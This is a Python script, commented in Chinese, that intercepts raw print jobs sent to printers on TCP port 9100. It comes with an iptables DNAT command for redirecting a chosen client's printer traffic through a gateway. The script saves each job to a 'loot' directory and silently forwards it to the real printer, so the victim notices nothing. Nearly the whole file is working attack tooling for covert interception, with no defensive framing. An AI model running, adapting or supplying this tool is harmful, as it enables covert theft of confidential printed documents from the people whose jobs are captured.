# print_capture.py —— 9100 RAW 打印流截获转发（MITM，抓打印内容）
#
# 原理：打印机 9100 端口是明文 RAW/PJL 通道，无认证无加密。
#       在网关/跳板上把目标机发往打印机 9100 的流量 DNAT 到本脚本，
#       脚本落盘原始字节后原样转发给打印机 —— 打印照常出纸，内容被完整留存。
#
# 用法：
#   python3 print_capture.py -l 9100 -t 192.168.2.3 -d /opt/loot/prints
#   网关侧：iptables -t nat -A PREROUTING -s <客户端IP> -p tcp --dport 9100 \
#             -j DNAT --to-destination <本机IP>:9100
#
import argparse, os, socket, struct, threading, time

def pipe(src, dst, sink=None, lock=None):
    try:
        while True:
            data = src.recv(65536)
            if not data: break
            if sink:
                with lock: sink.write(data); sink.flush()
            dst.sendall(data)
    except Exception:
        pass
    finally:
        for s in (src, dst):
            try: s.shutdown(socket.SHUT_RDWR)
            except Exception: pass
            try: s.close()
            except Exception: pass

def handle(cli, addr, target, outdir):
    ts = time.strftime('%Y%m%d_%H%M%S')
    path = os.path.join(outdir, f'job_{addr[0]}_{ts}.prn')
    os.makedirs(outdir, exist_ok=True)
    try:
        srv = socket.create_connection(target, timeout=6)
    except Exception as e:
        print(f"[-] 连打印机失败 {target}: {e}"); cli.close(); return
    f = open(path, 'wb'); lock = threading.Lock()
    print(f"[+] 抓取打印作业 <- {addr[0]}:{addr[1]}  -> {path}")
    t1 = threading.Thread(target=pipe, args=(cli, srv, f, lock), daemon=True)
    t2 = threading.Thread(target=pipe, args=(srv, cli), daemon=True)
    t1.start(); t2.start(); t1.join(); t2.join()
    f.close(); size = os.path.getsize(path)
    kind = 'RAW/PCL' if size else 'empty'
    print(f"[+] 作业结束 {path}  大小={size}B  ({kind})")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('-l','--listen', type=int, default=9100)
    ap.add_argument('-t','--target', required=True, help='真实打印机 ip:port')
    ap.add_argument('-d','--dir', default='/opt/loot/prints')
    a = ap.parse_args()
    if ':' in a.target:
        h,p = a.target.rsplit(':',1); target=(h,int(p))
    else:
        target=(a.target,9100)
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('0.0.0.0', a.listen)); s.listen(16)
    print(f"[*] 监听 :{a.listen}  -> {target[0]}:{target[1]}  落盘目录 {a.dir}")
    while True:
        cli, addr = s.accept()
        threading.Thread(target=handle, args=(cli, addr, target, a.dir), daemon=True).start()

if __name__ == '__main__':
    main()
